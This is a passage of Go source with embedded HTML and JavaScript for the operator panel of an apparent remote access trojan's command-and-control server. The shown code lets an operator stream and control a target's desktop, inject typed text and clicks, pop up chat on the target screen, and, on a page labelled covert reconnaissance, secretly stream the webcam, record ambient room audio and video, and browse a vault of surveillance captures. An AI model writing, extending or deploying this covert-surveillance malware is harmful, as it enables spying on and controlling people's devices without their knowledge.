    const box = document.querySelector('.ghost-viewport-box');
    if (feed && vc && box && ghostStreamActive && window.innerWidth <= 768) {
      const bounds = getImageContentBounds(feed);
      const boxRect = box.getBoundingClientRect();
      const posX = (bounds.left - boxRect.left) + (bounds.width * virtualX / 100);
      const posY = (bounds.top - boxRect.top) + (bounds.height * virtualY / 100);
      vc.style.left = posX + 'px';
      vc.style.top = posY + 'px';
      vc.style.display = 'block';
    } else if (vc) {
      vc.style.display = 'none';
    }
  }

  // Touchpad Virtual Pointer Movement & Tap
  const tp = document.getElementById('touchpad-area');
  if (tp) {
    let tpLastX = null;
    let tpLastY = null;
    let tpMoved = false;
    let isTouchActive = false;

    function handleTouchpadMove(cX, cY) {
      if (tpLastX !== null && tpLastY !== null) {
        const sens = 0.35 / Math.max(1.0, currentZoom);
        const deltaX = (cX - tpLastX) * sens;
        const deltaY = (cY - tpLastY) * sens;
        if (Math.abs(deltaX) > 0.05 || Math.abs(deltaY) > 0.05) {
          tpMoved = true;
          virtualX = Math.min(100, Math.max(0, virtualX + deltaX));
          virtualY = Math.min(100, Math.max(0, virtualY + deltaY));
          updateVirtualCursorUI();
          tpLastX = cX;
          tpLastY = cY;
        }
      } else {
        tpLastX = cX;
        tpLastY = cY;
      }
    }

    tp.addEventListener('touchstart', function(e) {
      isTouchActive = true;
      if (e.touches && e.touches[0]) {
        tpLastX = e.touches[0].clientX;
        tpLastY = e.touches[0].clientY;
        tpMoved = false;
      }
    }, { passive: true });

    tp.addEventListener('touchmove', function(e) {
      if (e.touches && e.touches[0]) {
        handleTouchpadMove(e.touches[0].clientX, e.touches[0].clientY);
      }
    }, { passive: true });

    tp.addEventListener('touchend', function(e) {
      if (!tpMoved) {
        dispatchVirtualClick('left');
      }
      tpLastX = null;
      tpLastY = null;
      setTimeout(function() { isTouchActive = false; }, 350);
    });

    tp.addEventListener('mousedown', function(e) {
      if (isTouchActive) return;
      tpLastX = e.clientX;
      tpLastY = e.clientY;
      tpMoved = false;
    });

    tp.addEventListener('mousemove', function(e) {
      if (isTouchActive) return;
      if (tpLastX !== null && e.buttons === 1) {
        handleTouchpadMove(e.clientX, e.clientY);
      }
    });

    tp.addEventListener('mouseup', function(e) {
      if (isTouchActive) return;
      if (!tpMoved) {
        dispatchVirtualClick('left');
      }
      tpLastX = null;
      tpLastY = null;
    });
  }

  // Vertical Scroll Strip Interaction
  const strip = document.getElementById('scroll-strip');
  if (strip) {
    let lastY = null;
    function handleScrollMove(clientY) {
      if (lastY !== null) {
        const delta = lastY - clientY;
        if (Math.abs(delta) > 6) {
          const dy = delta > 0 ? 4 : -4;
          fetch(getEndpointUrl('ghost/scroll?dy=' + dy));
          lastY = clientY;
        }
      } else {
        lastY = clientY;
      }
    }

    strip.addEventListener('touchstart', function(e) {
      if (e.touches && e.touches[0]) lastY = e.touches[0].clientY;
    }, { passive: true });

    strip.addEventListener('touchmove', function(e) {
      if (e.touches && e.touches[0]) {
        handleScrollMove(e.touches[0].clientY);
      }
    }, { passive: true });

    strip.addEventListener('touchend', function() { lastY = null; });

    strip.addEventListener('mousedown', function(e) { lastY = e.clientY; });
    strip.addEventListener('mousemove', function(e) {
      if (lastY !== null && e.buttons === 1) handleScrollMove(e.clientY);
    });
    strip.addEventListener('mouseleave', function() { lastY = null; });
    strip.addEventListener('mouseup', function() { lastY = null; });
  }

  // Touch Pinch-to-Zoom & Panning Engine (Page Scroll Prevention Enabled)
  const feedBox = document.querySelector('.ghost-viewport-box');
  if (feedBox) {
    feedBox.addEventListener('touchstart', function(e) {
      if (e.touches.length === 2) {
        e.preventDefault();
        initialPinchDist = Math.hypot(
          e.touches[0].clientX - e.touches[1].clientX,
          e.touches[0].clientY - e.touches[1].clientY
        );
        initialZoom = currentZoom;
      } else if (e.touches.length === 1) {
        isPanning = true;
        panStartX = e.touches[0].clientX - panX;
        panStartY = e.touches[0].clientY - panY;
      }
    }, { passive: false });

    feedBox.addEventListener('touchmove', function(e) {
      if (e.touches.length === 2 && initialPinchDist !== null) {
        e.preventDefault();
        const currentDist = Math.hypot(
          e.touches[0].clientX - e.touches[1].clientX,
          e.touches[0].clientY - e.touches[1].clientY
        );
        if (initialPinchDist > 0) {
          const factor = currentDist / initialPinchDist;
          currentZoom = Math.max(0.2, Math.min(4.0, initialZoom * factor));
          updateFeedTransform();
        }
      } else if (e.touches.length === 1 && isPanning) {
        e.preventDefault();
        panX = e.touches[0].clientX - panStartX;
        panY = e.touches[0].clientY - panStartY;
        updateFeedTransform();
      }
    }, { passive: false });

    feedBox.addEventListener('touchend', function(e) {
      if (e.touches.length < 2) initialPinchDist = null;
      if (e.touches.length === 0) isPanning = false;
    });
  }

  window.addEventListener('beforeunload', function() {
    if (ghostStreamActive) toggleGhostStream();
  });

  window.addEventListener('pagehide', function() {
    if (ghostStreamActive) toggleGhostStream();
  });

  document.addEventListener('visibilitychange', function() {
    if (document.hidden && ghostStreamActive) {
      toggleGhostStream();
    }
  });
});

function togglePcFullscreen() {
  const box = document.querySelector('.ghost-viewport-box');
  if (!box) return;

  if (!document.fullscreenElement && !document.webkitFullscreenElement) {
    if (box.requestFullscreen) {
      box.requestFullscreen();
    } else if (box.webkitRequestFullscreen) {
      box.webkitRequestFullscreen();
    }
  } else {
    if (document.exitFullscreen) {
      document.exitFullscreen();
    } else if (document.webkitExitFullscreen) {
      document.webkitExitFullscreen();
    }
  }
}

function onFullscreenChange() {
  const btn = document.getElementById('pc-fullscreen-btn');
  if (!btn) return;
  if (document.fullscreenElement || document.webkitFullscreenElement) {
    btn.innerText = '⛶ EXIT FULLSCREEN';
    btn.style.borderColor = 'var(--danger)';
    btn.style.color = 'var(--danger)';
  } else {
    btn.innerText = '⛶ FULL SCREEN';
    btn.style.borderColor = 'var(--neon-green)';
    btn.style.color = 'var(--neon-green)';
  }
}

document.addEventListener('fullscreenchange', onFullscreenChange);
document.addEventListener('webkitfullscreenchange', onFullscreenChange);

function dispatchScroll(dir) {
  const statusEl = document.getElementById('ghost-status');
  if (statusEl) {
    statusEl.innerText = 'STATUS: DISPATCHED_SCROLL_' + dir.toUpperCase();
    statusEl.style.color = 'var(--neon-green)';
  }
  fetch(getEndpointUrl('ghost/scroll?dir=' + dir))
  .then(r => r.json())
  .then(() => {
    setTimeout(() => {
      if (statusEl && ghostStreamActive) {
        statusEl.innerText = 'STATUS: SCREEN_STREAM_ACTIVE // LIVE_FRAME';
        statusEl.style.color = 'var(--neon-cyan)';
      }
    }, 1200);
  });
}

function autoExpandInput(el) {
  if (!el) return;
  el.style.height = 'auto';
  el.style.height = Math.min(Math.max(44, el.scrollHeight), 180) + 'px';
}

function sendTargetText() {
  const input = document.getElementById('remote-text-input');
  const statusEl = document.getElementById('ghost-status');
  if (!input || !input.value) return;
  const val = input.value;
  input.value = '';
  input.style.height = '44px';
  if (statusEl) {
    statusEl.innerText = 'STATUS: TYPING_REMOTE_TEXT -> ' + val;
    statusEl.style.color = 'var(--neon-green)';
  }
  fetch(getEndpointUrl('ghost/type?text=' + encodeURIComponent(val)))
  .then(r => r.json())
  .then(() => {
    setTimeout(() => {
      if (statusEl && ghostStreamActive) {
        statusEl.innerText = 'STATUS: SCREEN_STREAM_ACTIVE // LIVE_FRAME';
        statusEl.style.color = 'var(--neon-cyan)';
      }
    }, 1500);
  });
}

function getEndpointUrl(endpoint) {
  let base = window.location.pathname;
  if (base.endsWith('/')) base = base.slice(0, -1);
  if (base.endsWith('/ghost') || base.endsWith('/screen')) {
    base = base.substring(0, base.lastIndexOf('/'));
  }
  let url = (base ? base : '') + '/' + endpoint;
  const currentParams = new URLSearchParams(window.location.search);
  const storedKey = sessionStorage.getItem('c2_passcode');
  const params = [];
  if (currentParams.has('key')) {
    params.push('key=' + encodeURIComponent(currentParams.get('key')));
  } else if (storedKey) {
    params.push('key=' + encodeURIComponent(storedKey));
  }
  if (currentParams.has('deviceId')) {
    params.push('deviceId=' + encodeURIComponent(currentParams.get('deviceId')));
  }
  if (params.length > 0) {
    url += (url.includes('?') ? '&' : '?') + params.join('&');
  }
  return url;
}

function refreshGhostFrame() {
  if (!ghostStreamActive) return;
  fetch(getEndpointUrl('ghost/frame?t=' + Date.now()))
  .then(r => r.text())
  .then(data => {
    if (!ghostStreamActive) return;
    if (data && data.startsWith('data:image')) {
      const feed = document.getElementById('desktop-feed');
      const placeholder = document.getElementById('ghost-placeholder');
      if (feed) {
        feed.src = data;
        feed.style.display = 'block';
      }
      if (placeholder) placeholder.style.display = 'none';
      const statusEl = document.getElementById('ghost-status');
      if (statusEl && !statusEl.innerText.includes('DISPATCHED')) {
        statusEl.innerText = 'STATUS: SCREEN_STREAM_ACTIVE // LIVE_FRAME';
        statusEl.style.color = 'var(--neon-cyan)';
      }
    }
    if (ghostStreamActive) setTimeout(refreshGhostFrame, 40);
  })
  .catch(() => {
    if (ghostStreamActive) setTimeout(refreshGhostFrame, 500);
  });
}

function toggleGhostStream() {
  const btn = document.getElementById('ghost-toggle-btn');
  const placeholder = document.getElementById('ghost-placeholder');
  const feed = document.getElementById('desktop-feed');
  const statusEl = document.getElementById('ghost-status');
  const vc = document.getElementById('virtual-cursor');

  if (ghostStreamActive) {
    ghostStreamActive = false;
    fetch(getEndpointUrl('ghost/stop'), { method: 'POST' }).catch(() => {});
    if (vc) vc.style.display = 'none';
    if (btn) {
      btn.innerText = 'START STREAM';
      btn.style.borderColor = 'var(--neon-cyan)';
      btn.style.color = 'var(--neon-cyan)';
      btn.style.background = 'rgba(0, 242, 255, 0.08)';
    }
    if (feed) {
      feed.src = '';
      feed.style.display = 'none';
    }
    if (placeholder) {
      placeholder.innerText = 'REMOTE SCREEN READY';
      placeholder.style.display = 'block';
    }
    if (statusEl) {
      statusEl.innerText = 'STATUS: STREAM_STOPPED // SCREEN_BLACK';
      statusEl.style.color = 'var(--danger)';
    }
  } else {
    ghostStreamActive = true;
    if (btn) {
      btn.innerText = 'STOP STREAM';
      btn.style.borderColor = 'var(--danger)';
      btn.style.color = 'var(--danger)';
      btn.style.background = 'rgba(255, 49, 49, 0.12)';
    }
    refreshGhostFrame();
    if (statusEl) {
      statusEl.innerText = 'STATUS: STREAM_STARTING...';
      statusEl.style.color = 'var(--neon-cyan)';
    }
  }
}

function snapGhostScreenshot() {
  const statusEl = document.getElementById('ghost-status');
  if (statusEl) {
    statusEl.innerText = 'STATUS: CAPTURING_DESKTOP_SCREENSHOT...';
    statusEl.style.color = 'var(--neon-green)';
  }
  fetch(getEndpointUrl('ghost/frame?t=' + Date.now()))
  .then(r => r.text())
  .then(data => {
    if (data && data.startsWith('data:image')) {
      const feed = document.getElementById('desktop-feed');
      const placeholder = document.getElementById('ghost-placeholder');
      if (feed) {
        feed.src = data;
        feed.style.display = 'block';
      }
      if (placeholder) placeholder.style.display = 'none';
    }
    if (statusEl) {
      statusEl.innerText = 'STATUS: SCREENSHOT_CAPTURED_TO_VAULT';
      statusEl.style.color = 'var(--neon-green)';
    }
  })
  .catch(() => {});
}

const feedImg = document.getElementById('desktop-feed');
if (feedImg) {
  feedImg.addEventListener('click', function(e) {
    const rect = feedImg.getBoundingClientRect();
    const nw = feedImg.naturalWidth || rect.width;
    const nh = feedImg.naturalHeight || rect.height;
    const containerAspect = rect.width / rect.height;
    const imgAspect = nw / nh;

    let renderW = rect.width;
    let renderH = rect.height;
    let offsetX = 0;
    let offsetY = 0;

    if (containerAspect > imgAspect) {
      renderW = rect.height * imgAspect;
      offsetX = (rect.width - renderW) / 2;
    } else {
      renderH = rect.width / imgAspect;
      offsetY = (rect.height - renderH) / 2;
    }

    const clickXRel = e.clientX - rect.left - offsetX;
    const clickYRel = e.clientY - rect.top - offsetY;

    if (clickXRel < 0 || clickXRel > renderW || clickYRel < 0 || clickYRel > renderH) {
      return;
    }

    const clickX = Math.round((clickXRel / renderW) * 100);
    const clickY = Math.round((clickYRel / renderH) * 100);

    const statusEl = document.getElementById('ghost-status');
    if (statusEl) {
      statusEl.innerText = 'STATUS: DISPATCHED_CLICK (' + clickX + '%%, ' + clickY + '%%)';
      statusEl.style.color = 'var(--neon-yellow)';
    }

    fetch(getEndpointUrl('ghost/click?percentX=' + clickX + '&percentY=' + clickY), { method: 'POST' })
    .then(() => {
      if (ghostStreamActive) setTimeout(refreshGhostFrame, 300);
    });
  });
}

let lastOperatorChatCount = -1;
function refreshOperatorChatHistory() {
  fetch(getEndpointUrl('ghost/chat/history')).then(r => r.json()).then(list => {
    if (list && Array.isArray(list) && list.length !== lastOperatorChatCount) {
      lastOperatorChatCount = list.length;
      const box = document.getElementById('chat-thread-container');
      if (!box) return;
      box.innerHTML = '';
      if (list.length === 0) {
        box.innerHTML = '[STANDBY] Type a message below to pop up live CRT chat box on target screen...';
        return;
      }
      list.forEach(m => {
        let div = document.createElement('div');
        let isOp = m.sender === 'operator';
        div.style.cssText = 'padding:8px 12px; border-radius:10px; max-width:80%; font-size:0.8rem; word-break:break-word; ' +
          (isOp ? 'align-self:flex-end; background:rgba(0,242,255,0.12); border:1px solid rgba(0,242,255,0.3); color:#00f2ff;' :
                  'align-self:flex-start; background:rgba(57,255,20,0.12); border:1px solid rgba(57,255,20,0.3); color:#39ff14;');
        let tag = document.createElement('div');
        tag.style.cssText = 'font-size:0.6rem; font-weight:bold; margin-bottom:4px; opacity:0.8;';
        tag.innerText = isOp ? 'OPERATOR (YOU)' : 'TARGET DEVICE';
        div.appendChild(tag);
        if (m.text) { let t = document.createElement('div'); t.innerText = m.text; div.appendChild(t); }
        if (m.image) {
          let img = document.createElement('img');
          img.src = m.image;
          img.style.cssText = 'max-width:100%; max-height:180px; border-radius:6px; margin-top:6px; display:block; border:1px solid rgba(255,255,255,0.2);';
          div.appendChild(img);
        }
        box.appendChild(div);
      });
      box.scrollTop = box.scrollHeight;
    }
  }).catch(() => {});
}

function sendOperatorMessage() {
  const pcMsgEl = document.getElementById('operator-msg-input');
  const mobMsgEl = document.getElementById('operator-msg-input-mob');
  let txt = '';
  let activeMsgEl = null;

  if (pcMsgEl && pcMsgEl.value.trim() !== '') {
    txt = pcMsgEl.value.trim();
    activeMsgEl = pcMsgEl;
  } else if (mobMsgEl && mobMsgEl.value.trim() !== '') {
    txt = mobMsgEl.value.trim();
    activeMsgEl = mobMsgEl;
  }

  const senderPcEl = document.getElementById('operator-sender-input-pc');
  const senderMobEl = document.getElementById('operator-sender-input');
  let senderName = '';
  if (senderPcEl && senderPcEl.value.trim() !== '') {
    senderName = senderPcEl.value.trim();
  } else if (senderMobEl && senderMobEl.value.trim() !== '') {
    senderName = senderMobEl.value.trim();
  }

  if (txt) {
    fetch(getEndpointUrl('ghost/chat/send'), {
      method: 'POST',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: 'text=' + encodeURIComponent(txt) + '&sender=' + encodeURIComponent(senderName)
    }).then(() => {
      if (activeMsgEl) activeMsgEl.value = '';
      if (pcMsgEl) pcMsgEl.value = '';
      if (mobMsgEl) mobMsgEl.value = '';
      setTimeout(refreshOperatorChatHistory, 150);
    });
  }
}

function sendOperatorImage(el) {
  if (el.files && el.files[0]) {
    let reader = new FileReader();
    reader.onload = function(e) {
      let base64Img = e.target.result;
      fetch(getEndpointUrl('ghost/chat/send'), {
        method: 'POST',
        headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
        body: 'image=' + encodeURIComponent(base64Img)
      }).then(() => {
        el.value = '';
        setTimeout(refreshOperatorChatHistory, 200);
      });
    };
    reader.readAsDataURL(el.files[0]);
  }
}

function closeTargetChatOverlay() {
  fetch(getEndpointUrl('ghost/chat/close'), { method: 'POST' });
}

function clearTargetChatHistory() {
  fetch(getEndpointUrl('ghost/chat/clear'), { method: 'POST' }).then(() => {
    lastOperatorChatCount = -1;
    refreshOperatorChatHistory();
  });
}

setInterval(refreshOperatorChatHistory, 1000);
refreshOperatorChatHistory();
</script>
{{FOOTER}}
</body>
</html>`

	pageHtml = strings.Replace(pageHtml, "{{NAV_HEADER}}", navHeader, 1)
	pageHtml = strings.Replace(pageHtml, "{{FOOTER}}", footer, 1)
	return pageHtml
}

func renderVaultRows(key string) string {
	vaultDir := getVaultDir()
	files, err := os.ReadDir(vaultDir)
	if err != nil || len(files) == 0 {
		return `<tr><td colspan="4" style="padding: 15px; text-align: center; color: #888; font-family: monospace;">No media captured in vault yet. Use 'SNAP PHOTO' or 'RECORD 10S VIDEO' above.</td></tr>`
	}

	keyParam := ""
	if key != "" {
		keyParam = "&key=" + url.QueryEscape(key)
	}
	deviceIdParam := "&deviceId=" + url.QueryEscape(deviceID)

	var rows string
	for _, f := range files {
		if f.IsDir() {
			continue
		}
		info, err := f.Info()
		sizeStr := "N/A"
		timeStr := "N/A"
		if err == nil {
			sizeStr = fmt.Sprintf("%d B", info.Size())
			timeStr = info.ModTime().Local().Format("1/2/2006, 3:04:05 PM")
		}

		mediaType := "PHOTO"
		if strings.HasSuffix(f.Name(), ".mp4") {
			mediaType = "VIDEO"
		} else if strings.HasSuffix(f.Name(), ".wav") || strings.HasSuffix(f.Name(), ".mp3") || strings.HasSuffix(f.Name(), ".m4a") {
			mediaType = "AUDIO 🎙️"
		}

		fullPath := filepath.Join(vaultDir, f.Name())
		dlUrl := fmt.Sprintf("files/download?file=%s%s%s", url.QueryEscape(fullPath), keyParam, deviceIdParam)

		actionCell := fmt.Sprintf(`
			<button onclick="viewFile('%s')" class="btn btn-small" style="border-color:var(--neon-cyan); color:var(--neon-cyan); background:rgba(0,242,255,0.08); padding:3px 8px; font-size:0.65rem; font-family:'Orbitron', sans-serif !important;">VIEW</button>
			<a href="%s" class="btn btn-small" style="border-color:var(--neon-green); color:var(--neon-green); background:rgba(57,255,20,0.08); text-decoration:none; padding:3px 8px; font-size:0.65rem; font-family:'Orbitron', sans-serif !important;">DOWNLOAD</a>
			<button onclick="deleteVaultFile('%s')" class="btn btn-small" style="border-color:var(--danger); color:var(--danger); background:rgba(255,49,49,0.1); padding:3px 8px; font-size:0.65rem; font-family:'Orbitron', sans-serif !important;">DELETE</button>
		`, url.QueryEscape(fullPath), dlUrl, url.QueryEscape(fullPath))

		if mediaType == "AUDIO 🎙️" {
			actionCell = fmt.Sprintf(`
				<audio controls style="height: 28px; max-width: 180px; vertical-align: middle;"><source src="%s" type="audio/wav"></audio>
				<a href="%s" class="btn btn-small" style="border-color:var(--neon-green); color:var(--neon-green); background:rgba(57,255,20,0.08); text-decoration:none; padding:3px 8px; font-size:0.65rem; font-family:'Orbitron', sans-serif !important;">DOWNLOAD</a>
				<button onclick="deleteVaultFile('%s')" class="btn btn-small" style="border-color:var(--danger); color:var(--danger); background:rgba(255,49,49,0.1); padding:3px 8px; font-size:0.65rem; font-family:'Orbitron', sans-serif !important;">DELETE</button>
			`, dlUrl, dlUrl, url.QueryEscape(fullPath))
		}

		rows += fmt.Sprintf(`<tr style="border-bottom: 1px solid rgba(0,242,255,0.1);">
			<td style="padding: 8px 10px; color:#fff; font-family: monospace;">%s</td>
			<td style="padding: 8px 10px; color:var(--neon-cyan); font-family: monospace;">%s</td>
			<td style="padding: 8px 10px; color:#aaa; font-family: monospace;">%s (%s)</td>
			<td style="padding: 8px 10px; display: flex; gap: 5px; align-items: center;">%s</td>
		</tr>`, f.Name(), mediaType, sizeStr, timeStr, actionCell)
	}

	return rows
}

func renderCameraPage(key string) string {
	navHeader := renderNavHeader("camera", key)
	vaultRows := renderVaultRows(key)

	pageHtml := `<!DOCTYPE html>
<html>
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=0">
<title>LAB-RATS | OPTICS</title>
<link href="https://fonts.googleapis.com/css2?family=Aldrich&family=JetBrains+Mono:wght@400;700&family=Orbitron:wght@400;600;700;800;900&display=swap" rel="stylesheet">
<link rel="stylesheet" href="/c2/style.css">
<style>
body, h1, h2, h3, .btn, button, .nav a { font-family: 'Orbitron', sans-serif !important; }
@media (max-width: 768px) {
  .optics-viewport-box {
    width: 100% !important;
    max-width: 100% !important;
    height: 78vw !important;
    min-height: 300px !important;
    max-height: 570px !important;
    margin: 8px auto !important;
  }
}
</style>
</head>
<body>
<div class="container" style="padding-top: 1cm !important;">
  {{NAV_HEADER}}
  <div class="card" style="border-left: 3px solid var(--neon-green); text-align: center;">
    <h2 style="color: var(--neon-green); text-align: left !important; font-family: 'Orbitron', sans-serif !important; font-size: 1.52rem;">DESKTOP_OPTICS_HUB <span class="info-trigger" onclick="showInfo(event, 'DESKTOP_OPTICS_HUB', 'Live webcam video streaming, high-resolution snapshot capture, nightmode enhancement, and microphone audio recording.')">INFO</span></h2>
    <p style="color: #aaa; font-size: 0.72rem; margin-top: 5px; font-family: monospace; text-align: left;">[COVERT OPTICS STREAM & RECONNAISSANCE]</p>

    <div class="optics-viewport-box" style="margin: 20px auto; width: 100%; max-width: 1080px; min-height: 250px; aspect-ratio: 16/9; background: #000; border: 2px solid var(--neon-green); border-radius: 12px; overflow: hidden; padding: 10px; box-sizing: border-box; display: flex; align-items: center; justify-content: center; position: relative;">
      <div id="optics-placeholder" style="position: absolute; color: var(--neon-green); font-family: 'Orbitron', sans-serif !important; font-size: 1.1rem; letter-spacing: 2px; font-weight: bold; pointer-events: none; text-shadow: 0 0 15px var(--neon-green);">CAMERA FEED READY</div>
      <img id="optics-feed" style="width: 100%; height: 100%; object-fit: cover; display: none; border-radius: 8px; background: transparent; position: relative; z-index: 2;" src="data:image/gif;base64,R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7" alt="" onerror="this.style.display='none'">
    </div>

    <!-- 2-Line Optics Controls Layout -->
    <div style="display: flex; flex-direction: column; gap: 10px; width: 100%; max-width: 480px; margin: 15px auto 0 auto; box-sizing: border-box;">
      <!-- Line 1: Stream Controls -->
      <div style="display: flex; gap: 10px; width: 100%; justify-content: center;">
        <button id="optics-toggle-btn" onclick="toggleOpticsStream()" class="btn btn-small" style="flex: 1; border-color: var(--neon-green); color: var(--neon-green); background: rgba(57, 255, 20, 0.08); font-family: 'Orbitron', sans-serif !important; padding: 10px 0 !important; font-size: 0.75rem !important;">START STREAM</button>
        <button id="night-btn" onclick="toggleNightMode()" class="btn btn-small" style="flex: 1; border-color: var(--neon-yellow); color: var(--neon-yellow); background: rgba(255, 255, 0, 0.05); font-family: 'Orbitron', sans-serif !important; padding: 10px 0 !important; font-size: 0.75rem !important;">NIGHTMODE</button>
      </div>

      <!-- Line 2: Capture Controls -->
      <div style="display: flex; gap: 6px; width: 100%; justify-content: center; box-sizing: border-box;">
        <button onclick="snapOpticsPhoto()" class="btn btn-small" style="flex: 1; min-width: 0; border-color: var(--neon-cyan); color: var(--neon-cyan); background: rgba(0, 242, 255, 0.05); font-family: 'Orbitron', sans-serif !important; padding: 10px 2px !important; font-size: 0.68rem !important; white-space: nowrap !important; text-overflow: ellipsis; overflow: hidden;">📷 PHOTO</button>
        <button onclick="recordOpticsAudio()" class="btn btn-small" style="flex: 1; min-width: 0; border-color: var(--neon-cyan); color: var(--neon-cyan); background: rgba(0, 242, 255, 0.12); font-family: 'Orbitron', sans-serif !important; padding: 10px 2px !important; font-size: 0.68rem !important; white-space: nowrap !important; text-overflow: ellipsis; overflow: hidden;">🎙️ 10s MIC</button>
        <button onclick="recordOpticsVideo()" class="btn btn-small" style="flex: 1; min-width: 0; border-color: var(--danger); color: var(--danger); background: rgba(255, 49, 49, 0.1); font-family: 'Orbitron', sans-serif !important; padding: 10px 2px !important; font-size: 0.68rem !important; white-space: nowrap !important; text-overflow: ellipsis; overflow: hidden;">📹 10s VIDEO</button>
      </div>
    </div>

    <div id="optics-status" style="margin-top: 15px; font-size: 0.72rem; color: #888; font-family: monospace;">STATUS: READY</div>
  </div>

  <div class="card" style="border-left: 3px solid var(--neon-cyan); text-align: left !important; margin-top: 25px;">
    <h2 style="color: var(--neon-cyan); font-family: 'Orbitron', sans-serif !important; font-size: 1.52rem; margin-bottom: 15px;">COVERT_IMAGE/REC_VAULT <span class="info-trigger" onclick="showInfo(event, 'COVERT_IMAGE_VAULT', 'Access, preview, and download captured optics photos and recorded surveillance videos from target host.')">INFO</span></h2>
    <div style="border-bottom: 1px solid rgba(0, 242, 255, 0.3); margin: 15px 0 20px 0;"></div>
    <p style="color: #aaa; font-size: 0.75rem; font-family: monospace; margin-bottom: 15px;">[CAPTURED MEDIA VAULT] View and download snapped optics photos and recorded surveillance videos.</p>

    <div style="width: 100%; max-height: 380px; overflow-y: auto; overflow-x: auto; border-radius: 8px; border: 1px solid rgba(0,242,255,0.15);">
      <table style="width: 100%; border-collapse: separate; border-spacing: 0 4px; font-family: monospace; font-size: 0.75rem; text-align: left; white-space: nowrap;">
        <thead>
          <tr style="color: var(--neon-cyan); text-transform: uppercase; font-size: 0.7rem; border-bottom: 1px solid rgba(0,242,255,0.2);">
            <th style="padding: 8px 10px;">FILE NAME</th>
            <th style="padding: 8px 10px;">TYPE</th>
            <th style="padding: 8px 10px;">DETAILS</th>
            <th style="padding: 8px 10px;">ACTION</th>
          </tr>
        </thead>
        <tbody id="vault-table-body">
          {{VAULT_ROWS}}
        </tbody>
      </table>
    </div>
  </div>
  {{FOOTER}}
</div>

<script>
let opticsInterval = null;
let opticsNightModeActive = false;

function toggleNightMode() {
  const btn = document.getElementById('night-btn');
  const feed = document.getElementById('optics-feed');
  const statusEl = document.getElementById('optics-status');

  opticsNightModeActive = !opticsNightModeActive;

  if (opticsNightModeActive) {
    if (btn) {
      btn.style.background = 'var(--neon-yellow)';
      btn.style.color = '#000';
      btn.style.fontWeight = 'bold';
      btn.innerText = 'NIGHTMODE [ON]';
    }
    if (feed) {
      feed.style.filter = 'brightness(2.2) contrast(1.45) saturate(0.7) hue-rotate(-10deg)';
      feed.style.boxShadow = '0 0 25px rgba(255, 255, 0, 0.3)';
    }
    if (statusEl) {
      statusEl.innerText = 'STATUS: NIGHTMODE_ELECTRONIC_BOOST_ENGAGED [EV +2.2]';
      statusEl.style.color = 'var(--neon-yellow)';
    }
  } else {
    if (btn) {
      btn.style.background = 'rgba(255, 255, 0, 0.05)';
      btn.style.color = 'var(--neon-yellow)';
      btn.style.fontWeight = 'normal';
      btn.innerText = 'NIGHTMODE';
    }
    if (feed) {
      feed.style.filter = 'none';
      feed.style.boxShadow = 'none';
    }
    if (statusEl) {
      statusEl.innerText = 'STATUS: NIGHTMODE_DISABLED // STANDARD_EXPOSURE';
      statusEl.style.color = '#888';
    }
  }
}

function deleteVaultFile(encodedPath) {
  if (confirm('Delete this media file from vault?')) {
    const currentParams = new URLSearchParams(window.location.search);
    let urlStr = 'files/delete?file=' + encodedPath;
    const storedKey = sessionStorage.getItem('c2_passcode');
    if (currentParams.has('key')) {
      urlStr += '&key=' + encodeURIComponent(currentParams.get('key'));
    } else if (storedKey) {
      urlStr += '&key=' + encodeURIComponent(storedKey);
    }
    if (currentParams.has('deviceId')) urlStr += '&deviceId=' + encodeURIComponent(currentParams.get('deviceId'));

    fetch(urlStr)
    .then(r => r.json())
    .then(data => {
      if (data.success) {
        location.reload();
      } else {
        alert('Failed to delete file: ' + (data.error || 'Unknown error'));
      }
    })
    .catch(() => alert('Failed to delete file.'));
  }
}

function viewFile(encodedPath) {
  const modal = document.getElementById('file-view-modal');
  const body = document.getElementById('file-view-content');
  if (modal && body) {
    body.innerText = 'LOADING_MEDIA_CONTENT...';
    modal.style.display = 'flex';
    const currentParams = new URLSearchParams(window.location.search);
    let urlStr = 'files/view?file=' + encodedPath;
    const storedKey = sessionStorage.getItem('c2_passcode');
    if (currentParams.has('key')) {
      urlStr += '&key=' + encodeURIComponent(currentParams.get('key'));
    } else if (storedKey) {
      urlStr += '&key=' + encodeURIComponent(storedKey);
    }
    if (currentParams.has('deviceId')) urlStr += '&deviceId=' + encodeURIComponent(currentParams.get('deviceId'));

    fetch(urlStr)
    .then(r => r.text())
    .then(text => {
      body.innerText = text;
    })
    .catch(err => {
      body.innerText = '[ERROR] Failed to load media content: ' + err;
    });
  }
}

function getEndpointUrl(endpoint) {
  let base = window.location.pathname;
  if (base.endsWith('/')) base = base.slice(0, -1);
  if (base.endsWith('/camera') || base.endsWith('/optics')) {
    base = base.substring(0, base.lastIndexOf('/'));
  }
  let url = (base ? base : '') + '/' + endpoint;
  const currentParams = new URLSearchParams(window.location.search);
  const storedKey = sessionStorage.getItem('c2_passcode');
  const params = [];
  if (currentParams.has('key')) {
    params.push('key=' + encodeURIComponent(currentParams.get('key')));
  } else if (storedKey) {
    params.push('key=' + encodeURIComponent(storedKey));
  }
  if (currentParams.has('deviceId')) {
    params.push('deviceId=' + encodeURIComponent(currentParams.get('deviceId')));
  }
  if (params.length > 0) {
    url += (url.includes('?') ? '&' : '?') + params.join('&');
  }
  return url;
}

function recordOpticsAudio() {
  const statusEl = document.getElementById('optics-status');
  if (statusEl) {
    statusEl.innerText = 'STATUS: RECORDING_10S_AMBIENT_ROOM_AUDIO... [MIC_ACTIVE]';
    statusEl.style.color = 'var(--neon-cyan)';
  }
  fetch(getEndpointUrl('camera/audio?duration=10'))
  .then(r => r.json())
  .then(data => {
    if (data.success) {
      if (statusEl) {
        statusEl.innerText = 'STATUS: ROOM_AUDIO_RECORDING_SAVED_TO_VAULT';
        statusEl.style.color = 'var(--neon-green)';
      }
      setTimeout(() => location.reload(), 1200);
    } else {
      if (statusEl) {
        statusEl.innerText = 'STATUS: AUDIO_RECORD_FAILED // ' + (data.error || 'MIC_UNAVAILABLE');
        statusEl.style.color = 'var(--danger)';
      }
    }
  })
  .catch(() => {
    if (statusEl) {
      statusEl.innerText = 'STATUS: AUDIO_DISPATCH_TIMEOUT';
      statusEl.style.color = 'var(--danger)';
    }
  });
}

let opticsStreamActive = false;

window.addEventListener('beforeunload', function() {
